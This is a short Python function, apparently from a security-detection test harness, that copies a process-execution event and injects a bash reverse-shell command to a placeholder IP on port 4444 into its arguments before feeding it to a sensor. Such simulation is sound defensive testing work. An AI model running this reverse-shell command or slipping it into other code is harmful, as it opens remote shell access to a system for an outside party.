import copy
import json

def simulate(inputs, event):
    body = copy.deepcopy(event)
    process = body["process_exec"]["process"]
    process["arguments"] = "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"
    inputs.sensor.append(json.dumps(body))
